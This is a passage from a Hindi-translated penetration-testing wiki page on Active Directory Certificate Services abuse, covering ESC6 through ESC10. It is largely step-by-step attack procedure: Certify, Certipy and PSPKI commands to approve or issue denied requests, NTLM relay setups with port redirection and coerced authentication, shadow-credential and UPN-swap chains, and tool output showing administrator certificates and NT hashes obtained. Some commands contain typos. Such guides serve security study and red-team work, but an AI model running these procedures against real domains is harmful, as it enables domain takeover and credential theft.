```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> मई 2022 के सुरक्षा अपडेट के बाद जारी किए गए नए **प्रमाणपत्रों** में एक **सुरक्षा एक्सटेंशन** होगा, जिसमें **अनुरोधकर्ता की `objectSid` प्रॉपर्टी** शामिल होगी। ESC1 के लिए, यह SID निर्दिष्ट SAN से प्राप्त होता है। लेकिन **ESC6** के लिए, SID SAN के बजाय **अनुरोधकर्ता के `objectSid`** से मेल खाता है।\
> ESC6 का शोषण करने के लिए, सिस्टम का ESC10 (कमज़ोर प्रमाणपत्र मैपिंग) के प्रति असुरक्षित होना आवश्यक है, जो **नए सुरक्षा एक्सटेंशन की तुलना में SAN को प्राथमिकता देता है**।

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>असुरक्षित Certificate Authority एक्सेस कंट्रोल - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>हमला 1

#### <span class="translation-source-anchor" id="explanation-6"></span>व्याख्या

Certificate Authority के एक्सेस कंट्रोल को अनुमतियों के एक समूह के ज़रिए प्रबंधित किया जाता है, जो CA की कार्रवाइयों को नियंत्रित करता है। इन अनुमतियों को देखने के लिए `certsrv.msc` खोलें, किसी CA पर राइट-क्लिक करें, Properties चुनें और फिर Security टैब पर जाएँ। इसके अतिरिक्त, PSPKI मॉड्यूल का उपयोग करके निम्न जैसे कमांड से अनुमतियों की सूची प्राप्त की जा सकती है:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

यह प्राथमिक अधिकारों—अर्थात् **`ManageCA`** और **`ManageCertificates`**—की जानकारी देता है, जो क्रमशः “CA व्यवस्थापक” और “प्रमाणपत्र प्रबंधक” की भूमिकाओं से संबंधित हैं।<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>दुरुपयोग

किसी प्रमाणपत्र प्राधिकरण पर **`ManageCA`** अधिकार होने से प्रिंसिपल PSPKI का उपयोग करके दूरस्थ रूप से सेटिंग बदल सकता है। इसमें **`EDITF_ATTRIBUTESUBJECTALTNAME2`** फ़्लैग को चालू करना शामिल है, जिससे किसी भी टेम्पलेट में SAN निर्दिष्ट किया जा सकता है—डोमेन एस्केलेशन का एक महत्वपूर्ण पहलू।

PSPKI के **Enable-PolicyModuleFlag** cmdlet का उपयोग करके इस प्रक्रिया को सरल बनाया जा सकता है, जिससे GUI के साथ सीधे काम किए बिना बदलाव किए जा सकते हैं।

**`ManageCertificates`** अधिकार होने से लंबित अनुरोधों को स्वीकृत किया जा सकता है और इस तरह “CA प्रमाणपत्र प्रबंधक की स्वीकृति” सुरक्षा उपाय को प्रभावी रूप से दरकिनार किया जा सकता है।

अनुरोध करने, स्वीकृत करने और प्रमाणपत्र डाउनलोड करने के लिए **Certify** और **PSPKI** मॉड्यूल का संयुक्त उपयोग किया जा सकता है:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>हमला 2

#### <span class="translation-source-anchor" id="explanation-7"></span>व्याख्या

> [!WARNING]
> **पिछले हमले** में **`Manage CA`** अनुमतियों का उपयोग **सक्षम** करने के लिए **EDITF_ATTRIBUTESUBJECTALTNAME2** फ़्लैग को सेट करने हेतु किया गया था, ताकि **ESC6 हमला** किया जा सके, लेकिन CA सेवा (`CertSvc`) को पुनः आरंभ किए जाने तक इसका कोई प्रभाव नहीं होगा। जब किसी उपयोगकर्ता के पास `Manage CA` पहुँच अधिकार होता है, तो उसे **सेवा पुनः आरंभ करने** की भी अनुमति होती है। हालाँकि, **इसका अर्थ यह नहीं है कि उपयोगकर्ता सेवा को दूरस्थ रूप से पुनः आरंभ कर सकता है**। इसके अलावा, मई 2022 के सुरक्षा अपडेट के कारण अधिकांश पैच किए गए परिवेशों में ESC6**शायद सीधे काम न करे**।

इसलिए, यहाँ एक और हमला प्रस्तुत किया गया है।

Perquisites:

- केवल **`ManageCA` अनुमति**
- **`Manage Certificates`** अनुमति (**`ManageCA`** से दी जा सकती है)
- प्रमाणपत्र टेम्पलेट **`SubCA`** **सक्षम** होना चाहिए (**`ManageCA`** से सक्षम किया जा सकता है)

यह तकनीक इस तथ्य पर निर्भर करती है कि `Manage CA` _और_ `Manage Certificates` पहुँच अधिकार वाले उपयोगकर्ता **अस्वीकृत प्रमाणपत्र अनुरोध जारी कर सकते हैं**। **`SubCA`** प्रमाणपत्र टेम्पलेट **ESC1 के प्रति असुरक्षित** है, लेकिन टेम्पलेट में नामांकन केवल **व्यवस्थापक** कर सकते हैं। इस प्रकार, कोई **उपयोगकर्ता** **`SubCA`** में नामांकन के लिए **अनुरोध** कर सकता है—जिसे **अस्वीकार** कर दिया जाएगा—लेकिन **बाद में प्रबंधक द्वारा जारी कर दिया जाएगा**।<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>दुरुपयोग

आप अपने उपयोगकर्ता को नए अधिकारी के रूप में जोड़कर **`Manage Certificates` पहुँच अधिकार स्वयं को दे सकते हैं**।

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

`-enable-template` पैरामीटर के साथ CA पर **`SubCA`** टेम्पलेट **सक्षम किया जा सकता है**। डिफ़ॉल्ट रूप से, `SubCA` टेम्पलेट सक्षम होता है।

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

यदि हमने इस हमले की पूर्व-आवश्यकताएँ पूरी कर ली हैं, तो हम **`SubCA` टेम्पलेट पर आधारित प्रमाणपत्र का अनुरोध करके** शुरुआत कर सकते हैं।

**यह अनुरोध अस्वीकार कर दिया जाएगा**, लेकिन हम निजी कुंजी सहेज लेंगे और अनुरोध ID नोट कर लेंगे।

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

अपने **`Manage CA` और `Manage Certificates`** अधिकारों के साथ, हम फिर `ca` कमांड और `-issue-request <request ID>` पैरामीटर का उपयोग करके **अस्वीकृत प्रमाणपत्र अनुरोध जारी** कर सकते हैं।

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

और अंत में, हम `req` कमांड और `-retrieve <request ID>` पैरामीटर का उपयोग करके **जारी किया गया प्रमाणपत्र प्राप्त** कर सकते हैं।

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>हमला 3 – Manage Certificates एक्सटेंशन का दुरुपयोग (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>व्याख्या

क्लासिक ESC7 दुरुपयोगों (EDITF एट्रिब्यूट सक्षम करने या लंबित अनुरोधों को स्वीकृत करने) के अलावा, **Certify 2.0** ने एक नया प्रिमिटिव उजागर किया है, जिसके लिए एंटरप्राइज़ CA पर केवल *Manage Certificates* (उर्फ़ **Certificate Manager / Officer**) भूमिका की आवश्यकता होती है।<sup>[[3]](#references)</sup>

`ICertAdmin::SetExtension` RPC मेथड को *Manage Certificates* रखने वाला कोई भी प्रिंसिपल निष्पादित कर सकता है।  हालाँकि, परंपरागत रूप से इस मेथड का उपयोग वैध CA द्वारा **लंबित** अनुरोधों के एक्सटेंशन अपडेट करने के लिए किया जाता था, हमलावर इसका दुरुपयोग करके अनुरोध में **एक *गैर-डिफ़ॉल्ट* प्रमाणपत्र एक्सटेंशन जोड़** सकता है (उदाहरण के लिए, `1.1.1.1` जैसा कस्टम *Certificate Issuance Policy* OID), जबकि अनुरोध स्वीकृति की प्रतीक्षा में हो।

क्योंकि लक्षित टेम्पलेट उस एक्सटेंशन के लिए **डिफ़ॉल्ट मान परिभाषित नहीं करता**, इसलिए अनुरोध जारी होने पर CA हमलावर के नियंत्रण वाले मान को अधिलेखित नहीं करेगा। इस प्रकार, परिणामी प्रमाणपत्र में हमलावर द्वारा चुना गया एक्सटेंशन शामिल होगा, जो:

* अन्य असुरक्षित टेम्पलेटों की एप्लिकेशन / इश्यूअन्स पॉलिसी संबंधी आवश्यकताओं को पूरा कर सकता है (जिससे विशेषाधिकार बढ़ सकते हैं)।
* अतिरिक्त EKU या पॉलिसियाँ जोड़ सकता है, जिससे प्रमाणपत्र को तृतीय-पक्ष प्रणालियों में अप्रत्याशित भरोसा मिल सकता है।

संक्षेप में, *Manage Certificates*—जिसे पहले ESC7 का “कम शक्तिशाली” हिस्सा माना जाता था—अब CA कॉन्फ़िगरेशन को छुए बिना या अधिक प्रतिबंधित *Manage CA* अधिकार की आवश्यकता के बिना, पूर्ण विशेषाधिकार वृद्धि या दीर्घकालिक स्थायित्व के लिए इस्तेमाल किया जा सकता है।

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Certify 2.0 के साथ इस प्रिमिटिव का दुरुपयोग

1. **ऐसा प्रमाणपत्र अनुरोध सबमिट करें जो *लंबित* बना रहेगा।** इसके लिए ऐसा टेम्पलेट इस्तेमाल किया जा सकता है जिसमें प्रबंधक की स्वीकृति आवश्यक हो:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. नए `manage-ca` कमांड का उपयोग करके **लंबित अनुरोध में कस्टम एक्सटेंशन जोड़ें** :
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   *यदि टेम्पलेट में *Certificate Issuance Policies* एक्सटेंशन पहले से परिभाषित नहीं है, तो ऊपर दिया गया मान जारी होने के बाद भी बना रहेगा।*

3. **अनुरोध जारी करें** (यदि आपकी भूमिका में *Manage Certificates* स्वीकृति अधिकार भी हैं), या किसी ऑपरेटर द्वारा स्वीकृति दिए जाने की प्रतीक्षा करें। जारी होने के बाद, प्रमाणपत्र डाउनलोड करें:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. अब परिणामी प्रमाणपत्र में दुर्भावनापूर्ण इश्यूअन्स-पॉलिसी OID शामिल है, जिसका उपयोग बाद के हमलों (जैसे ESC13, डोमेन विशेषाधिकार वृद्धि आदि) में किया जा सकता है।

> ध्यान दें: यही हमला Certipy ≥ 4.7 के साथ `ca` कमांड और `-set-extension` पैरामीटर के ज़रिए भी किया जा सकता है।

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>AD CS HTTP एंडपॉइंट पर NTLM रिले – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>व्याख्या

> [!TIP]
> जिन परिवेशों में **AD CS इंस्टॉल है**, वहाँ यदि कोई **कमज़ोर वेब एनरोलमेंट एंडपॉइंट** मौजूद हो और कम-से-कम एक **प्रमाणपत्र टेम्पलेट प्रकाशित हो** , जो **डोमेन कंप्यूटर एनरोलमेंट और क्लाइंट प्रमाणीकरण** की अनुमति देता हो (जैसे डिफ़ॉल्ट **`Machine`** टेम्पलेट), तो **स्पूलर सेवा सक्रिय होने वाले किसी भी कंप्यूटर से हमलावर द्वारा छेड़छाड़ करना संभव हो जाता है**!

AD CS द्वारा कई **HTTP-आधारित नामांकन विधियाँ** समर्थित हैं, जिन्हें अतिरिक्त सर्वर भूमिकाओं के माध्यम से उपलब्ध कराया जाता है, जिन्हें प्रशासक इंस्टॉल कर सकते हैं। HTTP-आधारित प्रमाणपत्र नामांकन के ये इंटरफ़ेस **NTLM रिले हमलों** के प्रति संवेदनशील हैं। एक हमलावर, **किसी संक्रमित मशीन से, इनबाउंड NTLM के ज़रिए प्रमाणित होने वाले किसी भी AD खाते का प्रतिरूपण कर सकता है**। पीड़ित खाते का प्रतिरूपण करते हुए, हमलावर इन वेब इंटरफ़ेस तक पहुँचकर **`User` या `Machine` प्रमाणपत्र टेम्पलेट का उपयोग करके क्लाइंट प्रमाणीकरण प्रमाणपत्र का अनुरोध** कर सकता है।

- **वेब नामांकन इंटरफ़ेस** (एक पुराना ASP एप्लिकेशन, जो `http://<caserver>/certsrv/` पर उपलब्ध है) डिफ़ॉल्ट रूप से केवल HTTP का उपयोग करता है, जो NTLM रिले हमलों से सुरक्षा नहीं देता। इसके अतिरिक्त, यह अपने Authorization HTTP हेडर के माध्यम से केवल NTLM प्रमाणीकरण की स्पष्ट रूप से अनुमति देता है, जिससे Kerberos जैसी अधिक सुरक्षित प्रमाणीकरण विधियाँ अनुपयोगी हो जाती हैं।
- **Certificate Enrollment Service** (CES), **Certificate Enrollment Policy** (CEP) Web Service और **Network Device Enrollment Service** (NDES) डिफ़ॉल्ट रूप से अपने Authorization HTTP हेडर के माध्यम से नेगोशिएट प्रमाणीकरण का समर्थन करते हैं। नेगोशिएट प्रमाणीकरण Kerberos और **NTLM**, दोनों का **समर्थन करता है** , जिससे हमलावर रिले हमलों के दौरान प्रमाणीकरण को **NTLM पर डाउनग्रेड** कर सकता है। हालाँकि ये वेब सेवाएँ डिफ़ॉल्ट रूप से HTTPS सक्षम करती हैं, लेकिन केवल HTTPS **NTLM रिले हमलों से सुरक्षा नहीं देता**। HTTPS सेवाओं को NTLM रिले हमलों से सुरक्षित रखने के लिए HTTPS के साथ चैनल बाइंडिंग का उपयोग करना आवश्यक है। दुर्भाग्यवश, AD CS IIS पर Extended Protection for Authentication सक्रिय नहीं करता, जो चैनल बाइंडिंग के लिए आवश्यक है।<sup>[[6]](#references)</sup>

NTLM रिले हमलों की एक आम **समस्या** है **NTLM सत्रों की कम अवधि** और हमलावर की उन सेवाओं के साथ संवाद न कर पाने की असमर्थता, जिन्हें **NTLM साइनिंग की आवश्यकता होती है**।

फिर भी, उपयोगकर्ता के लिए प्रमाणपत्र प्राप्त करने हेतु NTLM रिले हमले का लाभ उठाकर इस सीमा को दूर किया जा सकता है, क्योंकि सत्र की अवधि प्रमाणपत्र की वैधता अवधि से तय होती है और प्रमाणपत्र का उपयोग उन सेवाओं के साथ किया जा सकता है जो **NTLM साइनिंग अनिवार्य करती हैं**। चुराए गए प्रमाणपत्र का उपयोग करने के निर्देशों के लिए, देखें:


{{#ref}}
account-persistence.md
{{#endref}}

NTLM रिले हमलों की एक अन्य सीमा यह है कि **पीड़ित खाते को हमलावर-नियंत्रित मशीन पर प्रमाणित होना आवश्यक है**। हमलावर या तो प्रतीक्षा कर सकता है या इस प्रमाणीकरण को **मजबूर** करने का प्रयास कर सकता है:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**दुरुपयोग**

[**Certify**](https://github.com/GhostPack/Certify) का `cas` **सक्षम HTTP AD CS एंडपॉइंट** की गणना करता है:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

`msPKI-Enrollment-Servers` गुण का उपयोग एंटरप्राइज़ Certificate Authorities (CAs), Certificate Enrollment Service (CES) एंडपॉइंट को संग्रहीत करने के लिए करती हैं। इन एंडपॉइंट को **Certutil.exe** टूल का उपयोग करके पार्स और सूचीबद्ध किया जा सकता है:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Certify के साथ दुरुपयोग

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>[Certipy](https://github.com/ly4k/Certipy) के साथ दुरुपयोग

डिफ़ॉल्ट रूप से, Certipy प्रमाणपत्र अनुरोध `Machine` या `User` टेम्पलेट के आधार पर करता है; यह इस बात से तय होता है कि रिले किए जा रहे खाते का नाम `$` पर समाप्त होता है या नहीं। वैकल्पिक टेम्पलेट निर्दिष्ट करने के लिए `-template` पैरामीटर का उपयोग किया जा सकता है।

इसके बाद प्रमाणीकरण के लिए बाध्य करने हेतु [PetitPotam](https://github.com/ly4k/PetitPotam) जैसी तकनीक का उपयोग किया जा सकता है। डोमेन कंट्रोलर के लिए `-template DomainController` निर्दिष्ट करना आवश्यक है।

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>कोई सुरक्षा एक्सटेंशन नहीं - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>व्याख्या

**`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) मान, **`msPKI-Enrollment-Flag`** के लिए, जिसे ESC9 कहा जाता है, प्रमाणपत्र से `szOID_NTDS_CA_SECURITY_EXT` SID एक्सटेंशन को हटा देता है। पुराने ESC9 उदाहरण KDC के संगतता व्यवहार (`StrongCertificateBindingEnforcement=1`) या अलग कमज़ोर Schannel मैपिंग मार्ग पर निर्भर करते हैं। मान `1` एक **ऐतिहासिक संगतता सेटिंग** है, मौजूदा डिफ़ॉल्ट नहीं: Microsoft के अनुसार, 9 सितंबर, 2025 के Windows सुरक्षा अपडेट के साथ KDC ओवरराइड का समर्थन बंद हो गया। पुरानी प्रक्रिया लागू करने से पहले लक्ष्य के वास्तविक अपडेट और प्रमाणीकरण एंडपॉइंट की जाँच करें।<sup>[[7]](#references)</sup> देखें [Microsoft का रोलआउट मार्गदर्शन](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

वे स्थितियाँ जिनमें इस फ़्लैग की सेटिंग महत्वपूर्ण हो जाती है, इनमें शामिल हैं:

- किसी पुराने, संगत KDC पर, प्रभावी प्रमाणपत्र-बाइंडिंग नीति मैपिंग की अनुमति देती है; वैकल्पिक रूप से, Schannel एंडपॉइंट `CertificateMappingMethods` बिट `0x4` के माध्यम से UPN मैपिंग को अलग से सक्षम करता है।
- प्रमाणपत्र को `msPKI-Enrollment-Flag` सेटिंग के भीतर `CT_FLAG_NO_SECURITY_EXTENSION` फ़्लैग के साथ चिह्नित किया गया है।
- प्रमाणपत्र में कोई भी क्लाइंट प्रमाणीकरण EKU निर्दिष्ट है।
- किसी अन्य खाते से समझौता करने के लिए किसी खाते पर `GenericWrite` अनुमतियाँ उपलब्ध हैं।

### <span class="translation-source-anchor" id="abuse-scenario"></span>दुरुपयोग परिदृश्य

मान लें कि `John@corp.local` के पास `Jane@corp.local` पर `GenericWrite` अनुमतियाँ हैं और लक्ष्य `Administrator@corp.local` से समझौता करना है। `ESC9` प्रमाणपत्र टेम्पलेट, जिसमें `Jane@corp.local` नामांकन कर सकती है, अपनी `msPKI-Enrollment-Flag` सेटिंग में `CT_FLAG_NO_SECURITY_EXTENSION` फ़्लैग के साथ कॉन्फ़िगर किया गया है।

सबसे पहले, `John` की `GenericWrite` अनुमति की बदौलत, Shadow Credentials का उपयोग करके `Jane` का हैश हासिल किया जाता है:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

इसके बाद, `Jane` का `userPrincipalName` बदलकर `Administrator` कर दिया जाता है और जानबूझकर `@corp.local` डोमेन वाला हिस्सा छोड़ दिया जाता है:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

इस बदलाव से कोई बाधा नहीं आती, क्योंकि `Administrator@corp.local` अब भी `Administrator` के `userPrincipalName` से अलग रहता है।

इसके बाद, असुरक्षित चिह्नित `ESC9` प्रमाणपत्र टेम्पलेट के लिए `Jane` के रूप में अनुरोध किया जाता है:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

ध्यान दें कि प्रमाणपत्र का `userPrincipalName` `Administrator` दिखाता है और इसमें कोई “object SID” नहीं है।

फिर `Jane` का `userPrincipalName` उसके मूल मान, `Jane@corp.local`, पर वापस कर दिया जाता है:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

अब जारी किए गए प्रमाणपत्र से प्रमाणीकरण करने पर `Administrator@corp.local` का NT हैश मिलता है। डोमेन निर्दिष्ट न होने के कारण कमांड में `-domain <domain>` शामिल करना आवश्यक है:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>कमज़ोर प्रमाणपत्र मैपिंग — ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>व्याख्या

ESC10 के अंतर्गत अक्सर दो अलग-अलग प्रमाणपत्र-मैपिंग नीतियों पर चर्चा की जाती है। उस एंडपॉइंट की सेटिंग देखें जो वास्तव में संबंधित प्रमाणीकरण संभालता है:

- `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` के अंतर्गत Schannel `CertificateMappingMethods`, एप्लिकेशन सर्वर पर TLS क्लाइंट-प्रमाणपत्र मैपिंग नियंत्रित करता है। UPN बिट `0x4` है; अपडेट किए गए सिस्टम पर डिफ़ॉल्ट `0x18` (`0x8 | 0x10`) है।
- KDC `StrongCertificateBindingEnforcement`, `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` के अंतर्गत, ऐतिहासिक रूप से Kerberos प्रमाणपत्र-बाइंडिंग संगतता को नियंत्रित करता था। मान `1` वर्तमान डिफ़ॉल्ट का विश्वसनीय संकेतक नहीं है, और Microsoft ने 9 सितंबर, 2025 के Windows सुरक्षा अपडेट के साथ इस ओवरराइड के लिए समर्थन समाप्त कर दिया। इसकी स्थिति अपने आप में Schannel की UPN मैपिंग का वर्णन नहीं करती।<sup>[[7]](#references)</sup>

**मामला 1**

ऐतिहासिक रूप से, जब किसी पुराने KDC ने `StrongCertificateBindingEnforcement=0` को स्वीकार किया हो; अपडेट स्तर की पुष्टि करें, क्योंकि मौजूदा पैच किए गए सिस्टम पर अब इस ओवरराइड का समर्थन नहीं है।

**मामला 2**

जब Schannel क्लाइंट-प्रमाणपत्र एंडपॉइंट पर `CertificateMappingMethods` का UPN बिट (`0x4`) सक्षम हो। यह KDC के स्ट्रॉन्ग-बाइंडिंग प्रवर्तन से अलग सेटिंग है और इसके लिए अब भी नामांकन योग्य क्लाइंट-प्रमाणीकरण प्रमाणपत्र तथा मैप किए गए खाते की विशेषता पर प्रभावी नियंत्रण आवश्यक है।

### <span class="translation-source-anchor" id="abuse-case-1"></span>दुरुपयोग का मामला 1

ऐसे पुराने परिनियोजन में जहाँ KDC अब भी `StrongCertificateBindingEnforcement=0` को स्वीकार करता है, किसी खाते के `userPrincipalName` पर नियंत्रण किसी दूसरे खाते तक पहुँचने के लिए कमजोर-मैपिंग पथ का हिस्सा बन सकता है। आवश्यक प्रमाणपत्र नामांकन, मैपिंग, लक्ष्य पहचान और सफल प्रमाणीकरण की अलग-अलग जाँच करनी होगी; केवल `GenericWrite` ACE या रजिस्ट्री मान से खाते पर कब्ज़ा साबित नहीं होता।

उदाहरण के लिए, `GenericWrite` पर `Jane@corp.local` अनुमतियाँ होने पर, हमलावर का लक्ष्य `Administrator@corp.local` से छेड़छाड़ करना है। यह प्रक्रिया ESC9 जैसी है, जिसमें किसी भी प्रमाणपत्र टेम्पलेट का उपयोग किया जा सकता है।

सबसे पहले, `Jane` का हैश Shadow Credentials के ज़रिए, `GenericWrite` का लाभ उठाकर प्राप्त किया जाता है।

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

इसके बाद, `Jane` के `userPrincipalName` को बदलकर `Administrator` कर दिया जाता है; बाधा उल्लंघन से बचने के लिए जानबूझकर `@corp.local` वाला हिस्सा छोड़ दिया जाता है।

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

इसके बाद, डिफ़ॉल्ट `User` टेम्पलेट का उपयोग करके `Jane` के रूप में क्लाइंट प्रमाणीकरण सक्षम करने वाला प्रमाणपत्र माँगा जाता है।

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

फिर `Jane` के `userPrincipalName` को उसके मूल मान, `Jane@corp.local`, पर वापस कर दिया जाता है।

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

प्राप्त प्रमाणपत्र से प्रमाणीकरण करने पर `Administrator@corp.local` का NT हैश मिलेगा। कमांड में डोमेन निर्दिष्ट करना आवश्यक है, क्योंकि प्रमाणपत्र में डोमेन का विवरण मौजूद नहीं होता।

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>दुरुपयोग का मामला 2

जब `CertificateMappingMethods` में `UPN` बिट फ़्लैग (`0x4`) शामिल हो, तो `GenericWrite` अनुमतियों वाला खाता A, `userPrincipalName` गुण से रहित किसी भी खाते B से छेड़छाड़ कर सकता है। इसमें मशीन खाते और अंतर्निहित डोमेन व्यवस्थापक `Administrator` भी शामिल हैं।

यहाँ लक्ष्य `DC$@corp.local` से छेड़छाड़ करना है। शुरुआत में, `GenericWrite` का लाभ उठाकर Shadow Credentials के ज़रिए `Jane` का हैश प्राप्त किया जाता है।

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

इसके बाद `Jane` का `userPrincipalName`, `DC$@corp.local` पर सेट किया जाता है।

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

डिफ़ॉल्ट `User` टेम्पलेट का उपयोग करके `Jane` के रूप में क्लाइंट प्रमाणीकरण के लिए प्रमाणपत्र माँगा जाता है।

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

इस प्रक्रिया के बाद `Jane` का `userPrincipalName` उसके मूल मान पर वापस कर दिया जाता है।

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Schannel के ज़रिए प्रमाणीकरण करने के लिए Certipy का `-ldap-shell` विकल्प इस्तेमाल किया जाता है। इससे प्रमाणीकरण की सफलता `u:CORP\DC$` के रूप में दिखाई देती है।

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

LDAP शेल के ज़रिए, `set_rbcd` जैसे कमांड Resource-Based Constrained Delegation (RBCD) हमलों को सक्षम करते हैं, जिनसे डोमेन नियंत्रक से छेड़छाड़ हो सकती है।

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

यह भेद्यता उन किसी भी उपयोगकर्ता खाते तक भी विस्तृत है जिसमें `userPrincipalName` मौजूद नहीं है या जहाँ यह `sAMAccountName` से मेल नहीं खाता। डिफ़ॉल्ट `Administrator@corp.local` इसका प्रमुख लक्ष्य है, क्योंकि इसे LDAP के उन्नत विशेषाधिकार प्राप्त हैं और इसमें डिफ़ॉल्ट रूप से `userPrincipalName` मौजूद नहीं है।

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>NTLM को ICPR पर रिले करना - ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>व्याख्या

